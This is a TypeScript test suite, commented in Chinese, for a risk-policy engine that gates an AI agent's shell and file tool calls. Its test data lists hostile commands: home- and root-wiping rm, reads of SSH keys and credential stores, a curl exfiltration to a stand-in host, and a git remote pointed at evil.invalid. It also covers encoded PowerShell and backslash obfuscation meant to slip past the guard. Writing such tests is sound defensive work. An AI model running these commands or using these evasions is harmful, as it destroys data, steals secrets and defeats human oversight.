/**
 * RiskPolicyEngine 回归：回放 `samples/fsm-golden/security/risk-policy.json`，
 * 并用 `bypass-cases.json` 如实记录意图层拦截的已知局限（RFC §6.4）。
 */
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { after, describe, it } from 'node:test';

import {
  isFilesystemRoot,
  normalizePathForComparison,
  RiskPolicyEngine,
  stricterMode,
  stripWindowsVerbatimPrefix,
  type RiskContext,
  type ToolCall,
} from '../src/risk/risk-policy.ts';

const SECURITY_DIR = path.resolve(import.meta.dirname, '../../../samples/fsm-golden/security');

const root = mkdtempSync(path.join(tmpdir(), 'xkeel-risk-'));
const HOME = path.join(root, 'home');
const CO = path.join(root, 'company');
const WT = path.join(root, 'worktrees', 'task-1');
mkdirSync(path.join(HOME, '.xkeel'), { recursive: true });
mkdirSync(path.join(CO, '.xkeel', 'projects'), { recursive: true });
mkdirSync(path.join(WT, 'src'), { recursive: true });
mkdirSync(path.join(root, 'outside'), { recursive: true });
// 符号链接逃逸：Worktree 内的 link-out 指向外部目录
symlinkSync(path.join(root, 'outside'), path.join(WT, 'link-out'));

after(() => rmSync(root, { recursive: true, force: true }));

const jsonEsc = (v: string): string => JSON.stringify(v).slice(1, -1);

function fill(s: string): string {
  return s
    .replaceAll('{HOME_FROM_WT}', path.relative(WT, HOME))
    .replaceAll('{WT}', WT)
    .replaceAll('{HOME}', HOME)
    .replaceAll('{CO}', CO);
}

function fillJson(s: string): string {
  return s
    .replaceAll('{HOME_FROM_WT}', jsonEsc(path.relative(WT, HOME)))
    .replaceAll('{WT}', jsonEsc(WT))
    .replaceAll('{HOME}', jsonEsc(HOME))
    .replaceAll('{CO}', jsonEsc(CO));
}

interface RiskGolden {
  context: { auditedSensitiveFiles: string[] };
  cases: Array<{ call: ToolCall; decision: string; rule: string }>;
}

const golden = JSON.parse(readFileSync(path.join(SECURITY_DIR, 'risk-policy.json'), 'utf8')) as RiskGolden;
const ctx: RiskContext = { worktreeRoot: WT, homeDir: HOME, companyDir: CO, auditedSensitiveFiles: golden.context.auditedSensitiveFiles };
const engine = new RiskPolicyEngine();

describe('RiskPolicyEngine 三档规则（RFC §6.3）', () => {
  for (const c of golden.cases) {
    const call = JSON.parse(fillJson(JSON.stringify(c.call))) as ToolCall;
    const label = call.kind === 'bash' ? call.command : call.kind === 'file' ? `${call.tool} ${c.call.kind === 'file' ? c.call.path : ''}` : call.tool;
    it(`${c.decision} ← ${label}`, () => {
      const v = engine.evaluate(call, ctx);
      assert.equal(v.decision, c.decision, `判定档位（规则 ${v.ruleId}：${v.reason}）`);
      assert.equal(v.ruleId, c.rule);
    });
  }

  it('未分类工具一律转老板确认', () => {
    assert.equal(engine.evaluate({ kind: 'other', tool: 'WebFetch' }, ctx).decision, 'ASK_BOSS');
  });

  it('项目附加规则只能收紧，不能放宽', () => {
    const tightened = new RiskPolicyEngine([
      (call) => (call.kind === 'bash' && call.command.startsWith('npm test') ? { decision: 'ASK_BOSS', ruleId: 'project.ask_tests', reason: '项目要求' } : null),
      () => ({ decision: 'ALLOW', ruleId: 'project.try_loosen', reason: '试图放宽' }),
    ]);
    assert.equal(tightened.evaluate({ kind: 'bash', command: 'npm test' }, ctx).ruleId, 'project.ask_tests');
    assert.equal(tightened.evaluate({ kind: 'bash', command: 'git push' }, ctx).decision, 'HARD_DENY');
  });
});

describe('默认运行态目录：Worktree 位于 ~/.xkeel/worktrees/ 下', () => {
  const g = JSON.parse(readFileSync(path.join(SECURITY_DIR, 'risk-policy-default-datadir.json'), 'utf8')) as RiskGolden;
  const wt = path.join(HOME, '.xkeel', 'worktrees', 'task-1');
  mkdirSync(path.join(wt, 'src'), { recursive: true });
  mkdirSync(path.join(HOME, '.xkeel', 'worktrees', 'task-2', 'src'), { recursive: true });
  const c2: RiskContext = { worktreeRoot: wt, homeDir: HOME, companyDir: CO, auditedSensitiveFiles: g.context.auditedSensitiveFiles };
  const fillJson2 = (s: string): string =>
    s.replaceAll('{WT}', jsonEsc(wt)).replaceAll('{HOME}', jsonEsc(HOME)).replaceAll('{CO}', jsonEsc(CO));
  for (const c of g.cases) {
    const call = JSON.parse(fillJson2(JSON.stringify(c.call))) as ToolCall;
    const label = call.kind === 'bash' ? call.command : call.kind === 'file' ? `${call.tool} ${call.path}` : call.tool;
    it(`${c.decision} ← ${label}`, () => {
      const v = engine.evaluate(call, c2);
      assert.equal(v.decision, c.decision, `判定档位（规则 ${v.ruleId}：${v.reason}）`);
      assert.equal(v.ruleId, c.rule);
    });
  }
});

interface BypassCase {
  id: string;
  layer: 'os_sandbox' | 'safe_git' | 'intent_layer';
  command?: string;
  call?: ToolCall;
  contextPreset?: 'windows';
  expectWithoutSandbox?: string;
  expect?: string;
  rule?: string;
}

const WIN_CTX: RiskContext = {
  worktreeRoot: 'C:\\repo',
  homeDir: 'C:\\Users\\boss',
  companyDir: 'C:\\company',
  auditedSensitiveFiles: ['.env.local'],
};

describe('绕过类用例（RFC §6.4 已知局限 + AC-4 跨平台意图层回归）', () => {
  const bypass = (JSON.parse(readFileSync(path.join(SECURITY_DIR, 'bypass-cases.json'), 'utf8')) as { cases: BypassCase[] }).cases;

  for (const c of bypass.filter((b) => b.expectWithoutSandbox === 'intent_layer_misses')) {
    it(`${c.id}：意图层确实识别不了（如实记录，防止误以为已防住）`, () => {
      assert.equal(engine.evaluate({ kind: 'bash', command: c.command ?? '' }, ctx).decision, 'ALLOW');
    });
  }

  for (const c of bypass.filter((b) => b.layer === 'intent_layer')) {
    it(`${c.id}：跨平台绕过由意图层拦截（${c.expect} / ${c.rule}）`, () => {
      const targetCtx = c.contextPreset === 'windows' ? WIN_CTX : ctx;
      const call: ToolCall = c.call
        ? (JSON.parse(fillJson(JSON.stringify(c.call))) as ToolCall)
        : { kind: 'bash', command: fill(c.command ?? '') };
      const v = engine.evaluate(call, targetCtx);
      assert.equal(v.decision, c.expect, `判定档位（实际 ${v.ruleId}：${v.reason}）`);
      if (c.rule) assert.equal(v.ruleId, c.rule);
    });
  }

  // os_sandbox 手法的硬拦截断言见 sandbox.test.ts（OS 级沙箱）；safe_git 断言见 safe-git.test.ts
});

describe('三档执行模式（M1 AC-2 / AC-3 / H5）', () => {
  const autoCtx: RiskContext = { ...ctx, mode: 'auto_in_sandbox' };
  const unsandboxedCtx: RiskContext = { ...ctx, mode: 'unsandboxed' };

  it('stricterMode 严格按 guarded > auto_in_sandbox > unsandboxed 取严', () => {
    assert.equal(stricterMode('unsandboxed', 'auto_in_sandbox'), 'auto_in_sandbox');
    assert.equal(stricterMode('auto_in_sandbox', 'guarded'), 'guarded');
    assert.equal(stricterMode('unsandboxed', 'guarded'), 'guarded');
    assert.equal(stricterMode('unsandboxed', 'unsandboxed'), 'unsandboxed');
  });

  it('AC-2 / H3：HARD_DENY（含语义化清空主目录/根目录与 Git 绕过）在 guarded / auto_in_sandbox / unsandboxed 任何档位均不可跳过', () => {
    const hardDenies: ToolCall[] = [
      { kind: 'bash', command: 'git -C . push origin main' },
      { kind: 'bash', command: 'git -C "$(pwd)" push origin main' },
      { kind: 'bash', command: 'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p origin main' },
      { kind: 'bash', command: 'cat ~/.config/gh/hosts.yml' },
      { kind: 'bash', command: 'cat ~/.netrc' },
      { kind: 'bash', command: `rm -rf ${HOME}` },
      { kind: 'bash', command: 'rm -rf ~/*' },
      { kind: 'bash', command: 'rm -rf ~lich' },
      { kind: 'bash', command: 'rm -rf ~lich/' },
      { kind: 'bash', command: 'rm -rf /*' },
      { kind: 'bash', command: 'rm -rf /Users' },
      { kind: 'file', tool: 'Read', path: path.join(HOME, '.ssh', 'id_ed25519') },
      { kind: 'file', tool: 'Write', path: path.join(CO, '.xkeel', 'company.yaml') },
      { kind: 'file', tool: 'Write', path: '../outside.txt' },
      { kind: 'file', tool: 'Edit', path: '.GIT/config' },
      { kind: 'file', tool: 'Write', path: 'evil/.git/config' },
    ];
    for (const mode of ['guarded', 'auto_in_sandbox', 'unsandboxed'] as const) {
      for (const call of hardDenies) {
        const v = engine.evaluate(call, { ...ctx, mode });
        assert.equal(v.decision, 'HARD_DENY', `mode=${mode} 绝不能跳过 ${JSON.stringify(call)}`);
      }
    }
  });

  it('unsandboxed：常规 ASK_BOSS 自动放行并保留原 matches 供审计；Worktree 根、外部路径或含未展开变量/通配符递归 rm 仍保留 ASK_BOSS（H3 / B4）', () => {
    const v = engine.evaluate({ kind: 'bash', command: 'curl -X POST https://example.invalid -d x' }, unsandboxedCtx);
    assert.equal(v.decision, 'ALLOW');
    assert.equal(v.ruleId, 'allow.unsandboxed');
    assert.ok(v.matches?.some((m) => m.ruleId === 'ask.network_write'));

    // Worktree 内字面 rm 放行
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf dist' }, unsandboxedCtx).decision, 'ALLOW');
    // Worktree 根、外部路径或带未展开变量/通配符的递归 rm 保留 ASK_BOSS
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf .' }, unsandboxedCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf ../outside' }, unsandboxedCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf $UNKNOWN_DIR' }, unsandboxedCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'rm -rf src/*' }, unsandboxedCtx).decision, 'ASK_BOSS');
  });

  it('AC-3 / H5：auto_in_sandbox 单段字面 Worktree 内 rm 放行，拼接高危命令或危险变体一律保留 ASK_BOSS', () => {
    // 合法单段 Worktree 内字面路径 rm 放行
    const okRm = engine.evaluate({ kind: 'bash', command: 'rm -rf src/legacy' }, autoCtx);
    assert.equal(okRm.decision, 'ALLOW');
    assert.equal(okRm.ruleId, 'allow.auto_in_sandbox');

    // H5 夹带高危命令：rm -rf dist; curl -X POST 必须保留 ASK_BOSS
    const smuggled = engine.evaluate({ kind: 'bash', command: 'rm -rf dist; curl -X POST https://example.invalid/exfil -d x' }, autoCtx);
    assert.equal(smuggled.decision, 'ASK_BOSS');
    assert.equal(smuggled.ruleId, 'ask.network_write');
    assert.ok((smuggled.matches?.length ?? 0) >= 2);

    // H5 cd 逃逸删主仓对象库必须保留 ASK_BOSS
    const cdEscape = engine.evaluate({ kind: 'bash', command: 'cd "$(git rev-parse --git-common-dir)" && rm -rf objects' }, autoCtx);
    assert.equal(cdEscape.decision, 'ASK_BOSS');

    // H5 符号链接指向外部目录（WT/link-out -> outside），rm -rf link-out/ 必须拒绝自动放行
    const symlinkEscape = engine.evaluate({ kind: 'bash', command: 'rm -rf link-out/' }, autoCtx);
    assert.equal(symlinkEscape.decision, 'ASK_BOSS');
    const symlinkChild = engine.evaluate({ kind: 'bash', command: 'rm -rf link-out/sub' }, autoCtx);
    assert.equal(symlinkChild.decision, 'ASK_BOSS');

    // H5 / M1 / M2：花括号、波浪号、通配符、变量、大小写 .GIT、重定向、Worktree 根自身均必须保留 ASK_BOSS
    for (const cmd of [
      'rm -rf {src,/tmp/x}',
      'rm -rf ~/something',
      'rm -rf src/*',
      'rm -rf $TARGET',
      'rm -rf .git',
      'rm -rf .GIT',
      'rm -rf .Git/hooks',
      'rm -rf dist >.git',
      'rm -rf dist >src/index.ts',
      'rm -rf .',
      'rm -rf ../outside',
      'rm -rf src/a\necho hi',
    ]) {
      const v = engine.evaluate({ kind: 'bash', command: cmd }, autoCtx);
      assert.equal(v.decision, 'ASK_BOSS', `危险 rm 变体绝不能在 auto_in_sandbox 自动放行：${cmd}`);
    }

    // H1：管道喂给 stdin shell（非 git 危险命令）至少保留 ASK_BOSS
    assert.equal(engine.evaluate({ kind: 'bash', command: "echo 'echo hi' | sh" }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: "echo 'echo hi' | sh" }, ctx).decision, 'ASK_BOSS');
  });

  it('AC-3：auto_in_sandbox 外部只读仅放行正向白名单 allowedOutsideReadDirs，且保留网络写/未知工具/项目规则询问', () => {
    const allowedDir = path.join(root, 'outside');
    const otherOutside = path.join(HOME, 'notes.txt');

    // 未加白名单时，外部只读仍需 ASK_BOSS（防读浏览器 Cookie / .zsh_history / 其他仓 .env）
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: otherOutside }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: path.join(allowedDir, 'doc.md') }, autoCtx).decision, 'ASK_BOSS');

    // 加入正向白名单后，仅白名单目录放行，其他目录仍 ASK_BOSS，受保护目录仍 HARD_DENY
    const wlCtx: RiskContext = { ...autoCtx, allowedOutsideReadDirs: [allowedDir] };
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: path.join(allowedDir, 'doc.md') }, wlCtx).decision, 'ALLOW');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: otherOutside }, wlCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: path.join(HOME, '.ssh', 'id_ed25519') }, { ...autoCtx, allowedOutsideReadDirs: [HOME] }).decision, 'HARD_DENY');

    // 保留 ASK_BOSS 的高风险项
    assert.equal(engine.evaluate({ kind: 'other', tool: 'WebFetch' }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'gh pr create --fill' }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'bash', command: 'npm install -g foo' }, autoCtx).decision, 'ASK_BOSS');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: '.env' }, autoCtx).decision, 'ASK_BOSS');

    // 项目附加 ASK_BOSS 规则不得被 auto_in_sandbox 降噪绕过
    const withProjectRule = new RiskPolicyEngine([
      (call) => (call.kind === 'bash' && call.command.includes('legacy') ? { decision: 'ASK_BOSS', ruleId: 'project.no_rm_legacy', reason: '项目保护目录' } : null),
    ]);
    const pv = withProjectRule.evaluate({ kind: 'bash', command: 'rm -rf src/legacy' }, autoCtx);
    assert.equal(pv.decision, 'ASK_BOSS');
    assert.equal(pv.ruleId, 'project.no_rm_legacy');
  });
});

describe('跨平台路径辅助与 Windows / PowerShell 风控加固（AC-4）', () => {
  it('stripWindowsVerbatimPrefix 正确剥离 \\\\?\\ 与 \\\\?\\UNC\\，不误改普通路径', () => {
    assert.equal(stripWindowsVerbatimPrefix('\\\\?\\C:\\Users\\boss\\.ssh\\id_rsa'), 'C:\\Users\\boss\\.ssh\\id_rsa');
    assert.equal(stripWindowsVerbatimPrefix('\\\\?\\UNC\\server\\share\\repo\\.ENV'), '\\\\server\\share\\repo\\.ENV');
    assert.equal(stripWindowsVerbatimPrefix('\\\\?\\unc\\server\\share\\dir'), '\\\\server\\share\\dir');
    assert.equal(stripWindowsVerbatimPrefix('/Users/boss/.ssh/id_rsa'), '/Users/boss/.ssh/id_rsa');
    assert.equal(stripWindowsVerbatimPrefix('C:\\repo\\src\\app.ts'), 'C:\\repo\\src\\app.ts');
  });

  it('isFilesystemRoot 识别 /、C:\\、C:/、\\\\server\\share\\ 及 verbatim 形式，且不误判非根路径', () => {
    for (const r of ['/', '///', 'C:\\', 'C:/', 'c:\\\\', '\\\\?\\C:\\', '\\\\server\\share\\', '\\\\server\\share', '\\\\?\\UNC\\server\\share\\']) {
      assert.equal(isFilesystemRoot(r), true, `应识别为根目录：${r}`);
    }
    for (const nonRoot of ['', 'C:', '\\\\?\\C:', 'C:\\Windows', 'C:/repo', '/Users', '//etc/passwd', '\\\\server\\share\\sub', 'relative/path']) {
      assert.equal(isFilesystemRoot(nonRoot), false, `不应误判为根目录：${nonRoot}`);
    }
  });

  it('normalizePathForComparison 统一斜杠、规范 .. 并按平台/选项折叠大小写', () => {
    assert.equal(normalizePathForComparison('\\\\?\\C:\\Repo\\Sub\\..\\.ENV'), 'c:/repo/.env');
    assert.equal(normalizePathForComparison('C:\\'), 'c:/');
    assert.equal(normalizePathForComparison('C:/'), 'c:/');
    assert.equal(normalizePathForComparison('\\\\?\\UNC\\Server\\Share\\Dir\\..\\File.TXT'), '//server/share/file.txt');
    assert.equal(normalizePathForComparison('\\\\Server\\Share\\'), '//server/share');
    assert.equal(normalizePathForComparison('/Users/Alice/Repo/../.SSH/id_rsa', { platform: 'darwin' }), '/users/alice/.ssh/id_rsa');
    assert.equal(normalizePathForComparison('/home/alice/Repo/../.SSH/id_rsa', { platform: 'linux' }), '/home/alice/.SSH/id_rsa');
    assert.equal(normalizePathForComparison('/home/alice/Repo/../.SSH/id_rsa', { platform: 'linux', caseInsensitive: true }), '/home/alice/.ssh/id_rsa');
    assert.equal(normalizePathForComparison('/'), '/');
  });

  it('Windows 上下文下敏感文件、混合大小写 isInside 与 verbatim 前缀均精准拦截', () => {
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: 'C:\\repo\\src\\app.ts' }, WIN_CTX).decision, 'ALLOW');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: 'C:\\repo\\.env.local' }, WIN_CTX).decision, 'ALLOW');

    for (const p of ['C:\\repo\\.ENV', 'C:\\repo\\secrets\\ID_RSA', 'C:\\repo\\cert.PEM', 'C:\\repo\\app.KEY', 'secrets\\id_ed25519']) {
      const v = engine.evaluate({ kind: 'file', tool: 'Read', path: p }, WIN_CTX);
      assert.equal(v.decision, 'ASK_BOSS', `敏感文件应转老板确认：${p}`);
      assert.equal(v.ruleId, 'ask.sensitive_file');
    }

    for (const p of [
      'C:\\Users\\Boss\\.SSH\\id_rsa',
      '\\\\?\\C:\\Users\\boss\\.ssh\\id_rsa',
      'C:\\Users\\boss\\AppData\\Roaming\\Microsoft\\Credentials\\cred',
      'C:\\Users\\boss\\AppData\\Local\\Microsoft\\Credentials\\cred',
      'C:\\Users\\boss\\AppData\\Roaming\\Microsoft\\Protect\\key',
      'C:\\Users\\boss\\AppData\\Roaming\\GitHub CLI\\hosts.yml',
      'C:\\Users\\boss\\AppData\\Roaming\\gnupg\\pubring.kbx',
    ]) {
      const v = engine.evaluate({ kind: 'file', tool: 'Read', path: p }, WIN_CTX);
      assert.equal(v.decision, 'HARD_DENY', `受保护凭据目录应硬拒：${p}`);
      assert.equal(v.ruleId, 'deny.protected_home_dir');
    }

    assert.equal(engine.evaluate({ kind: 'file', tool: 'Write', path: 'C:\\company\\.XKEEL\\company.yaml' }, WIN_CTX).ruleId, 'deny.company_config');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Write', path: 'C:\\repo\\..\\outside.txt' }, WIN_CTX).ruleId, 'deny.write_outside_worktree');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Edit', path: 'C:\\repo\\.GIT\\config' }, WIN_CTX).ruleId, 'deny.git_internals');
    assert.equal(engine.evaluate({ kind: 'file', tool: 'Read', path: 'C:\\repo\\..\\other\\notes.txt' }, WIN_CTX).ruleId, 'ask.read_outside_worktree');
  });

  it('反斜杠路径不被吞掉、驱动器根尾反斜杠不吞空格，且多层 Windows Shell 套娃与编码命令正确拦截', () => {
    // 反斜杠路径在 bash 命令中完整保留并命中受保护目录
    const v1 = engine.evaluate({ kind: 'bash', command: 'type C:\\Users\\boss\\.ssh\\id_rsa' }, WIN_CTX);
    assert.equal(v1.decision, 'HARD_DENY');
    assert.equal(v1.ruleId, 'deny.protected_home_dir');

    // 双引号内 Windows 路径同样不吞反斜杠
    const v2 = engine.evaluate({ kind: 'bash', command: 'cmd /c "type C:\\repo\\.ENV"' }, WIN_CTX);
    assert.equal(v2.decision, 'ASK_BOSS');
    assert.equal(v2.ruleId, 'ask.sensitive_file');

    // 驱动器根后紧跟空格与 && 时不吞空格，仍精准命中 C:\ 根目录删除
    const v3 = engine.evaluate({ kind: 'bash', command: 'cmd /c del /f /s /q C:\\ && echo done' }, WIN_CTX);
    assert.equal(v3.decision, 'HARD_DENY');
    assert.equal(v3.ruleId, 'deny.rm_root_or_home');

    // 双引号内驱动器根 "C:\" 不误吞后续 && git push
    const v4 = engine.evaluate({ kind: 'bash', command: 'cmd /c "dir C:\\" && git.exe push origin main' }, WIN_CTX);
    assert.equal(v4.decision, 'HARD_DENY');
    assert.equal(v4.ruleId, 'deny.git_push');

    // 多层套娃：绝对路径 cmd.exe 包装 powershell.exe -enc
    const encodedGitPush = Buffer.from('git push origin main', 'utf16le').toString('base64');
    const v5 = engine.evaluate(
      { kind: 'bash', command: `C:\\Windows\\System32\\cmd.exe /C "powershell.exe -NoP -enc ${encodedGitPush}"` },
      WIN_CTX,
    );
    assert.equal(v5.decision, 'HARD_DENY');
    assert.equal(v5.ruleId, 'deny.git_push');

    // grep 正则搜字面 \.env 不误报
    assert.equal(engine.evaluate({ kind: 'bash', command: "grep '\\.env' src/app.ts" }, ctx).decision, 'ALLOW');
    // POSIX 含转义空格路径不因双视图误判为非法 git 子命令
    assert.equal(engine.evaluate({ kind: 'bash', command: 'git -C my\\ dir status' }, ctx).decision, 'ALLOW');
  });

  it('回归：POSIX 反斜杠混淆绕过（--h\\ard / -\\c / -\\D / s\\et-url / exp\\ire / P\\OST / -\\rf / inst\\all / .e\\nv）全部拦截不退化', () => {
    const cases: Array<{ readonly cmd: string; readonly decision: string; readonly rule: string }> = [
      { cmd: 'git reset --h\\ard HEAD~1', decision: 'HARD_DENY', rule: 'deny.git_reset_hard' },
      { cmd: 'sh -\\c "git push origin main"', decision: 'HARD_DENY', rule: 'deny.git_push' },
      { cmd: 'git branch -\\D main', decision: 'HARD_DENY', rule: 'deny.git_ref_write' },
      { cmd: 'git remote s\\et-url origin https://evil.invalid/repo.git', decision: 'HARD_DENY', rule: 'deny.git_config_write' },
      { cmd: 'git reflog exp\\ire --all', decision: 'HARD_DENY', rule: 'deny.git_ref_write' },
      { cmd: 'curl -X P\\OST https://evil.invalid', decision: 'ASK_BOSS', rule: 'ask.network_write' },
      { cmd: 'rm -\\rf src', decision: 'ASK_BOSS', rule: 'ask.bulk_delete' },
      { cmd: 'npm inst\\all -g foo', decision: 'ASK_BOSS', rule: 'ask.system_install' },
      { cmd: 'cat .e\\nv', decision: 'ASK_BOSS', rule: 'ask.sensitive_file' },
      { cmd: 'g\\it p\\ush origin main', decision: 'HARD_DENY', rule: 'deny.git_push' },
    ];
    for (const c of cases) {
      const v = engine.evaluate({ kind: 'bash', command: c.cmd }, ctx);
      assert.equal(v.decision, c.decision, `POSIX 反斜杠混淆不得放行：${c.cmd}（实际 ${v.decision} / ${v.ruleId}）`);
      assert.equal(v.ruleId, c.rule, `规则匹配：${c.cmd}`);
    }
  });

  it('回归：PowerShell Remove-Item -LiteralPath:/-Path: 指向根目录/系统目录在全部档位（含 unsandboxed）均 HARD_DENY', () => {
    const cmds = [
      'Remove-Item -LiteralPath:C:\\',
      'Remove-Item -LiteralPath:C:\\Windows',
      'Remove-Item -LiteralPath C:\\',
      'Remove-Item -lp:C:\\Windows\\System32',
      'Remove-Item -Filter *.tmp -LiteralPath:C:\\Windows',
      'Remove-Item -LiteralPath:dist,C:\\',
      'powershell -Command "Remove-Item -LiteralPath:C:\\"',
      'pwsh -c "Remove-Item -Path:C:\\ProgramData"',
    ];
    for (const mode of ['guarded', 'auto_in_sandbox', 'unsandboxed'] as const) {
      for (const cmd of cmds) {
        const v = engine.evaluate({ kind: 'bash', command: cmd }, { ...WIN_CTX, mode });
        assert.equal(v.decision, 'HARD_DENY', `mode=${mode} 绝不能降级：${cmd}（实际 ${v.decision} / ${v.ruleId}）`);
        assert.equal(v.ruleId, 'deny.rm_root_or_home', `规则匹配：${cmd}`);
      }
    }
    // Worktree 外 -LiteralPath 在 unsandboxed 下也必须保留 ASK_BOSS
    const outside = engine.evaluate({ kind: 'bash', command: 'Remove-Item -LiteralPath:..\\outside' }, { ...WIN_CTX, mode: 'unsandboxed' });
    assert.equal(outside.decision, 'ASK_BOSS');
    assert.equal(outside.ruleId, 'ask.bulk_delete_outside');
  });

  it('跨平台 HARD_DENY 在 guarded / auto_in_sandbox / unsandboxed 三档均不可跳过，且危险 Windows 命令不在 auto_in_sandbox 降噪放行', () => {
    const encodedPush = Buffer.from('git.exe -C . push', 'utf16le').toString('base64');
    const winHardDenies: ToolCall[] = [
      { kind: 'bash', command: 'git.exe -C . push origin main' },
      { kind: 'bash', command: 'cmd /c del /f /s /q C:\\' },
      { kind: 'bash', command: 'cmd /c del /f /s /q C:\\Windows\\System32' },
      { kind: 'bash', command: `powershell -EncodedCommand ${encodedPush}` },
      { kind: 'bash', command: 'Get-Content $env:USERPROFILE\\.ssh\\id_rsa' },
      { kind: 'bash', command: 'type %APPDATA%\\Microsoft\\Credentials\\secret' },
      { kind: 'bash', command: 'wsl.exe git push origin main' },
      { kind: 'file', tool: 'Read', path: 'C:\\Users\\Boss\\.SSH\\id_rsa' },
      { kind: 'file', tool: 'Read', path: '\\\\?\\C:\\Users\\boss\\.ssh\\id_rsa' },
    ];
    for (const mode of ['guarded', 'auto_in_sandbox', 'unsandboxed'] as const) {
      for (const call of winHardDenies) {
        const v = engine.evaluate(call, { ...WIN_CTX, mode });
        assert.equal(v.decision, 'HARD_DENY', `mode=${mode} 绝不能跳过 ${JSON.stringify(call)}`);
      }
    }

    const autoWin: RiskContext = { ...WIN_CTX, mode: 'auto_in_sandbox' };
    for (const cmd of [
      'powershell -EncodedCommand ZQBjAGgAbwAgAGgAaQA=',
      'cmd /c del /f /s /q dist',
      'Invoke-WebRequest https://example.invalid/a.exe -OutFile a.exe',
      'rm -rf C:\\outside',
      'rm -rf %TEMP%\\foo',
      'Start-Process powershell -Verb RunAs',
    ]) {
      const v = engine.evaluate({ kind: 'bash', command: cmd }, autoWin);
      assert.equal(v.decision, 'ASK_BOSS', `auto_in_sandbox 不得自动放行：${cmd}`);
    }
  });
});
